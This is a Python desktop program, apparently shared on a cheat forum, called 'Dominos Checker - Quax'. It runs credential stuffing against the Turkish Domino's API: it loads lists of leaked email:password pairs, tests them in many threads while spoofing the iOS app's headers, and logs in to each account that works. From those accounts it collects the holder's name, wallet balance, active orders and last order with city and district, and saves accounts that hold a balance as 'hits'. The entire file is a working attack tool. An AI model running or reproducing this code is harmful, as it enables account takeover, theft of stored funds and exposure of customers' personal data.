import requests
import threading
import queue
import json
import os
import time
from datetime import datetime
import customtkinter as ctk
from tkinter import filedialog, messagebox
import webbrowser

# GUI Theme and Colors
ctk.set_appearance_mode("Dark")

COLORS = {
    "bg": "#0B0E14",
    "sidebar": "#0F1219",
    "card": "#141824",
    "accent": "#7B61FF",
    "hit": "#2ECC71",
    "fail": "#E74C3C",
    "error": "#F1C40F",
    "text": "#E1E1E1",
    "text_dim": "#8E8E93"
}

class PremiumCard(ctk.CTkFrame):
    def __init__(self, master, title, value, color, icon_text="⚡", **kwargs):
        super().__init__(master, fg_color=COLORS["card"], corner_radius=12, border_width=1, border_color="#1F232D", **kwargs)
        self.grid_columnconfigure(1, weight=1)
        self.icon_label = ctk.CTkLabel(self, text=icon_text, font=ctk.CTkFont(size=20), text_color=color)
        self.icon_label.grid(row=0, column=0, padx=(15, 10), pady=20)
        self.info_frame = ctk.CTkFrame(self, fg_color="transparent")
        self.info_frame.grid(row=0, column=1, sticky="w")
        self.title_label = ctk.CTkLabel(self.info_frame, text=title.upper(), font=ctk.CTkFont(size=11, weight="bold"), text_color=COLORS["text_dim"])
        self.title_label.pack(anchor="w")
        self.value_label = ctk.CTkLabel(self.info_frame, text=value, font=ctk.CTkFont(size=22, weight="bold"), text_color="white")
        self.value_label.pack(anchor="w")

class DominosEliteGUI(ctk.CTk):
    def __init__(self):
        super().__init__()

        self.title("Dominos Checker - Quax")
        self.geometry("1150x850")
        self.configure(fg_color=COLORS["bg"])

        # Variables
        self.combo_path = ""
        self.thread_count = ctk.IntVar(value=20)
        self.is_running = False
        self.account_queue = queue.Queue()
        
        # Stats
        self.hits = 0; self.customs = 0; self.fails = 0; self.errors = 0; self.checked = 0; self.total = 0
        self.start_time = 0

        self.base_url = "https://frontend.dominos.com.tr/api"
        self.headers = {
            "device-info": "Unique-Info: 444D7419-D634-4205-AD5B-2CCF7890595C Model: iPad Brand-Info: Apple Build-Number: 7.3.0 SystemVersion: 26.2",
            "appversion": "IOS-7.3.0",
            "User-Agent": "Dominos/7.3.0 CFNetwork/3860.300.31 Darwin/25.2.0",
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "tr-TR,tr;q=0.9",
            "Content-Type": "application/json;charset=utf-8"
        }

        self.setup_ui()
        self.update_stats_loop()
        webbrowser.open("https://cheatglobal.com/members/paris.377122/")

    def setup_ui(self):
        self.grid_columnconfigure(0, weight=1)
        self.grid_rowconfigure(2, weight=1)

        # Header
        self.header_frame = ctk.CTkFrame(self, fg_color=COLORS["sidebar"], corner_radius=0, height=70)
        self.header_frame.grid(row=0, column=0, sticky="ew")
        self.header_frame.grid_columnconfigure(0, weight=1)
        self.title_label = ctk.CTkLabel(self.header_frame, text="DOMINOS CHECKER - QUAX", font=ctk.CTkFont(size=22, weight="bold"), text_color=COLORS["accent"])
        self.title_label.grid(row=0, column=0, padx=30, pady=15, sticky="w")
        self.status_label = ctk.CTkLabel(self.header_frame, text="● OFFLINE", font=ctk.CTkFont(size=12), text_color=COLORS["text_dim"])
        self.status_label.grid(row=0, column=1, padx=30, pady=15, sticky="e")

        # Stats Cards
        self.stats_frame = ctk.CTkFrame(self, fg_color="transparent")
        self.stats_frame.grid(row=1, column=0, padx=20, pady=15, sticky="ew")
        self.stats_frame.grid_columnconfigure((0, 1, 2, 3, 4), weight=1)

        self.card_checked = PremiumCard(self.stats_frame, "Checked", "0 / 0", COLORS["accent"], "⚡")
        self.card_checked.grid(row=0, column=0, padx=5, sticky="nsew")
        self.card_hits = PremiumCard(self.stats_frame, "Hits", "0", COLORS["hit"], "✔️")
        self.card_hits.grid(row=0, column=1, padx=5, sticky="nsew")
        self.card_customs = PremiumCard(self.stats_frame, "Customs", "0", "#3498DB", "⭐")
        self.card_customs.grid(row=0, column=2, padx=5, sticky="nsew")
        self.card_bad = PremiumCard(self.stats_frame, "Bads", "0", COLORS["fail"], "❌")
        self.card_bad.grid(row=0, column=3, padx=5, sticky="nsew")
        self.card_errors = PremiumCard(self.stats_frame, "Errors", "0", COLORS["error"], "⚠️")
        self.card_errors.grid(row=0, column=4, padx=5, sticky="nsew")

        # Workspace
        self.work_frame = ctk.CTkFrame(self, fg_color=COLORS["card"], corner_radius=15)
        self.work_frame.grid(row=2, column=0, padx=20, pady=(0, 20), sticky="nsew")
        self.work_frame.grid_columnconfigure(0, weight=1)
        self.work_frame.grid_rowconfigure(2, weight=1)

        # Control Row
        self.ctrl_row = ctk.CTkFrame(self.work_frame, fg_color="transparent")
        self.ctrl_row.grid(row=0, column=0, padx=20, pady=15, sticky="ew")
        self.btn_load = ctk.CTkButton(self.ctrl_row, text="LOAD COMBO", font=ctk.CTkFont(weight="bold"), fg_color=COLORS["accent"], height=35, command=self.load_combo)
        self.btn_load.pack(side="left", padx=(0, 20))
        self.lbl_threads = ctk.CTkLabel(self.ctrl_row, text="Threads: 20", font=ctk.CTkFont(size=12))
        self.lbl_threads.pack(side="left")
        self.thread_slider = ctk.CTkSlider(self.ctrl_row, from_=1, to=50, variable=self.thread_count, width=180)
        self.thread_slider.pack(side="left", padx=10)
        self.thread_count.trace_add("write", lambda *args: self.lbl_threads.configure(text=f"Threads: {self.thread_count.get()}"))
        self.btn_start = ctk.CTkButton(self.ctrl_row, text="START", font=ctk.CTkFont(weight="bold"), fg_color=COLORS["hit"], height=35, width=120, command=self.toggle_check)
        self.btn_start.pack(side="right")

        # Info Row (CPM/Time)
        self.info_row = ctk.CTkFrame(self.work_frame, fg_color="transparent")
        self.info_row.grid(row=1, column=0, padx=20, pady=(0, 10), sticky="ew")
        self.lbl_cpm = ctk.CTkLabel(self.info_row, text="CPM: 0", font=ctk.CTkFont(size=13, weight="bold"))
        self.lbl_cpm.pack(side="left", padx=10)
        self.lbl_elapsed = ctk.CTkLabel(self.info_row, text="TIME: 00:00:00", font=ctk.CTkFont(size=13, weight="bold"))
        self.lbl_elapsed.pack(side="left", padx=10)
        self.progress_bar = ctk.CTkProgressBar(self.info_row, height=8)
        self.progress_bar.pack(side="right", fill="x", expand=True, padx=20)
        self.progress_bar.set(0)

        # Tabview
        self.tabview = ctk.CTkTabview(self.work_frame, fg_color="#0D1117")
        self.tabview.grid(row=2, column=0, padx=20, pady=(0, 20), sticky="nsew")
        
        self.tab_logs = self.tabview.add("LOGS")
        self.tab_hits = self.tabview.add("HITS")
        self.tab_customs = self.tabview.add("CUSTOMS")
        self.tab_bads = self.tabview.add("BADS")
        self.tab_errors = self.tabview.add("ERRORS")

        # Create textboxes for each tab
        self.boxes = {}
        for tab_name, tab_obj in zip(["LOGS", "HITS", "CUSTOMS", "BADS", "ERRORS"], [self.tab_logs, self.tab_hits, self.tab_customs, self.tab_bads, self.tab_errors]):
            box = ctk.CTkTextbox(tab_obj, fg_color="transparent", font=ctk.CTkFont(family="Consolas", size=12), border_width=0)
            box.pack(fill="both", expand=True)
            # Tag konfigürasyonları
            box.tag_config("HIT", foreground=COLORS["hit"])
            box.tag_config("CUSTOM", foreground="#E67E22") # Orange
            box.tag_config("BAD", foreground=COLORS["fail"])
            box.tag_config("ERROR", foreground=COLORS["error"])
            self.boxes[tab_name] = box

    def log_to_tab(self, tab, msg, prefix="⚡", tag=None):
        timestamp = datetime.now().strftime("%H:%M:%S")
        formatted_msg = f"[{timestamp}] {prefix} {msg}\n"
        
        # Hedef tab'a renkli ekle
        self.boxes[tab].insert("end", formatted_msg, tag)
        self.boxes[tab].see("end")
        
        # Her şeyi LOGS tabına da renkli ekle
        if tab != "LOGS":
            self.boxes["LOGS"].insert("end", formatted_msg, tag)
            self.boxes["LOGS"].see("end")

    def load_combo(self):
        path = filedialog.askopenfilename(filetypes=[("Text files", "*.txt")])
        if path:
            self.combo_path = path
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                lines = [l.strip() for l in f if ":" in l]
                self.total = len(lines)
            self.card_checked.value_label.configure(text=f"0 / {self.total}")
            self.log_to_tab("LOGS", f"Combo loaded: {os.path.basename(path)} ({self.total} accounts)")
            # Yeni combo yüklendiğinde kuyruğu temizle ki en baştan başlasın
            while not self.account_queue.empty():
                try: self.account_queue.get_nowait()
                except: break

    def toggle_check(self):
        if not self.combo_path:
            messagebox.showwarning("Warning", "Please load a combo file!")
            return

        if self.is_running:
            self.is_running = False
            self.btn_start.configure(text="START", fg_color=COLORS["hit"])
            self.status_label.configure(text="● OFFLINE", text_color=COLORS["text_dim"])
        else:
            self.is_running = True
            self.btn_start.configure(text="STOP", fg_color=COLORS["fail"])
            self.status_label.configure(text="● ONLINE", text_color=COLORS["hit"])
            
            # Sadece kuyruk boşsa veya ilk defa başlıyorsa doldur
            if self.account_queue.empty():
                self.hits = 0; self.customs = 0; self.fails = 0; self.errors = 0; self.checked = 0
                self.start_time = time.time()
                for box in self.boxes.values(): box.delete("1.0", "end")
                
                with open(self.combo_path, "r", encoding="utf-8", errors="ignore") as f:
                    for line in f:
                        if ":" in line: self.account_queue.put(line.strip())
            
            # Start workers
            for _ in range(self.thread_count.get()):
                threading.Thread(target=self.worker_loop, daemon=True).start()

    def update_stats_loop(self):
        if self.is_running:
            self.card_checked.value_label.configure(text=f"{self.checked} / {self.total}")
            self.card_hits.value_label.configure(text=str(self.hits))
            self.card_customs.value_label.configure(text=str(self.customs))
            self.card_bad.value_label.configure(text=str(self.fails))
            self.card_errors.value_label.configure(text=str(self.errors))
            
            elapsed = time.time() - self.start_time
            self.lbl_elapsed.configure(text=f"TIME: {time.strftime('%H:%M:%S', time.gmtime(elapsed))}")
            cpm = int((self.checked / elapsed) * 60) if elapsed > 0 else 0
            self.lbl_cpm.configure(text=f"CPM: {cpm}")
            if self.total > 0: self.progress_bar.set(self.checked / self.total)

        self.after(1000, self.update_stats_loop)

    def worker_loop(self):
        while self.is_running and not self.account_queue.empty():
            try: account = self.account_queue.get_nowait()
            except: break

            email, password = account.split(":")
            result, capture = self.check_account(email, password)
            self.checked += 1

            if result == "HIT":
                balance = float(capture.get("balance", "0"))
                name = f"{capture['name']} {capture['surname']}"
                log_msg = f"{email}:{password} | {name} | Bakiye: {balance} TL | Aktif Sipariş: {capture['active_orders']} | Son Sipariş: {capture['last_order']}"
                
                if balance > 0:
                    self.hits += 1
                    self.log_to_tab("HITS", log_msg, "✔️", "HIT")
                    with open("hits.txt", "a", encoding="utf-8") as f: f.write(log_msg + "\n")
                else:
                    self.customs += 1
                    self.log_to_tab("CUSTOMS", log_msg, "⭐", "CUSTOM")
                    with open("customs.txt", "a", encoding="utf-8") as f: f.write(log_msg + "\n")
            elif result == "FAIL":
                self.fails += 1
                self.log_to_tab("BADS", f"{email}:{password}", "❌", "BAD")
            else:
                self.errors += 1
                self.log_to_tab("ERRORS", f"{email}:{password}", "⚠️", "ERROR")
            
            self.account_queue.task_done()

        if self.account_queue.empty() and self.is_running:
            self.is_running = False
            self.after(0, lambda: self.btn_start.configure(text="START", fg_color=COLORS["hit"]))
            self.after(0, lambda: messagebox.showinfo("Done", "Checking completed!"))

    def get_initial_session(self):
        try:
            res = requests.post(f"{self.base_url}/initialize", headers=self.headers, json={"serviceType": "Delivery", "orderItems": [], "couponItems": [], "amount": {"menuAmount": 0, "paymentAmount": 0, "adjustmentAmount": 0, "discountAmount": 0, "discountKey": {}, "digitalOfferState": False, "amountWithoutDiscount": 0, "notificationRule": False, "discountType": "Percent", "minimumBasketAmount": 0, "discountDetail": {}}, "trackerCode": "2D9695", "extensionData": {}, "promotionDiscount": 0, "availableCoupons": {}, "allOrderItems": []}, timeout=10)
            if res.status_code == 200: return res.json().get("authorization"), res.cookies.get("Dominos.Session")
        except: pass
        return None, None

    def get_capture_data(self, auth_token, session_cookie):
        capture = {"balance": "0", "active_orders": "Yok", "last_order": "Yok"}
        
        # Base headers for all capture requests
        base_headers = self.headers.copy()
        base_headers["Authorization"] = f"Bearer {auth_token}"
        cookies = {"Dominos.Session": session_cookie}

        # 1. Wallet / Bakiye ( gateway-external domain )
        try:
            wallet_url = "https://gateway-external.dominos.com.tr/api/v1/wallet/overview?basketAmount=0&isCustomer=true"
            res = requests.get(wallet_url, headers=base_headers, cookies=cookies, timeout=5)
            if res.status_code == 200:
                data = res.json()
                balance = data.get("data", {}).get("balanceDetail", {}).get("balance", "0")
                capture["balance"] = str(balance)
        except: pass

        # 2. Active Orders / Aktif Sipariş ( frontend domain )
        try:
            active_url = "https://frontend.dominos.com.tr/api/customer/activeOrders"
            res = requests.get(active_url, headers=base_headers, cookies=cookies, timeout=5)
            if res.status_code == 200:
                data = res.json()
                if isinstance(data, list) and len(data) > 0:
                    capture["active_orders"] = f"{len(data)} Aktif"
        except: pass

        # 3. Last Orders / Son Sipariş ( frontend domain )
        try:
            last_url = "https://frontend.dominos.com.tr/api/customer/lastOrders"
            res = requests.get(last_url, headers=base_headers, cookies=cookies, timeout=5)
            if res.status_code == 200:
                data = res.json()
                if isinstance(data, list) and len(data) > 0:
                    last = data[0]
                    date = last.get("takenDate", "").split("T")[0]
                    text = last.get("orderText", "").replace("\r\n", " ").strip()
                    city = last.get("addressCity", "")
                    county = last.get("addressCounty", "")
                    capture["last_order"] = f"{date} | {text} | Adres: {city}/{county}"
        except: pass
        
        return capture

    def check_account(self, email, password):
        tk, sc = self.get_initial_session()
        if not tk: return "ERROR", None
        h = self.headers.copy(); h["Authorization"] = f"Bearer {tk}"; h["api-version"] = "2"; h["servicetype"] = "CarryOut"
        cookies = {"Dominos.Session": sc}
        try:
            res = requests.post(f"{self.base_url}/authentication", headers=h, cookies=cookies, json={"email": email, "password": password, "typeCode": 1, "channelCode": "IPHONE", "isSure": True, "route": "/", "walletRegister": False}, timeout=10)
            if res.status_code == 200:
                data = res.json()
                # Yeni token ve cookie'yi al
                ntk = res.headers.get("authorization", tk)
                if ntk and ntk.startswith("Bearer "): ntk = ntk[7:]
                
                nsc = res.cookies.get("Dominos.Session", sc)
                
                cust = data.get("customer", {})
                capture = {"name": cust.get("name", ""), "surname": cust.get("surname", "")}
                capture.update(self.get_capture_data(ntk, nsc))
                return "HIT", capture
            elif res.status_code == 404: return "FAIL", None
        except: pass
        return "ERROR", None

if __name__ == "__main__":
    app = DominosEliteGUI()
    app.mainloop()
